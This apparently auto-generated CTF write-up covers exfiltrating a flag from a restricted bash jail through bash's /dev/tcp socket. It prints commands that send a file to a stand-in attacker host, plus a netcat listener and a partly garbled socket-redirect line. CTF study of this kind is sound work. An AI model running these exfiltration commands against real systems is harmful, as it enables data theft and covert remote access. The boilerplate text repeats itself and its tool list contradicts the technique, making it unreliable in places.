# CTF Misc - Bash Jails & Restricted Shells - dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8E48BCF38D2EF9C3`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/bashjails.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#devtcp-exfiltration-from-minimal-command-set-otw-advent-2018
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Only cat, echo, and dd are available — no curl, wget, nc, python. Bash exposes /dev/tcp// as a virtual socket file; redirecting to it opens a raw TCP connection without any extra binary.

## Concept

Apply the documented dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018) technique when a challenge shows the same pattern.

## Objective

Apply the documented dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Only cat, echo, and dd are available — no curl, wget, nc, python. Bash exposes /dev/tcp// as a virtual socket file; redirecting to it opens a raw TCP connection without any extra b
- dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018)

## Tools

curl, wget, netcat, python, file

## Phases

### analysis: Recognize dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018)

Only cat, echo, and dd are available — no curl, wget, nc, python. Bash exposes /dev/tcp// as a virtual socket file; redirecting to it opens a raw TCP connection without any extra binary.

### exploitation: dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018)

Apply the documented dev/tcp exfiltration from minimal command set (otw advent 2018) technique with challenge-specific parameters and inspect the result.

```bash
cat /opt/flag > /dev/tcp/attacker.example/8081
# attacker side:
nc -lvnp 8081
```

### analysis: dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018) (implementation 2)

Apply the documented dev/tcp exfiltration from minimal command set (otw advent 2018) technique with challenge-specific parameters and inspect the result.

```bash
exec 3<> /dev/tcp/attacker.example/8081
cat &3 2>&3
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/bashjails.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#devtcp-exfiltration-from-minimal-command-set-otw-advent-2018

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
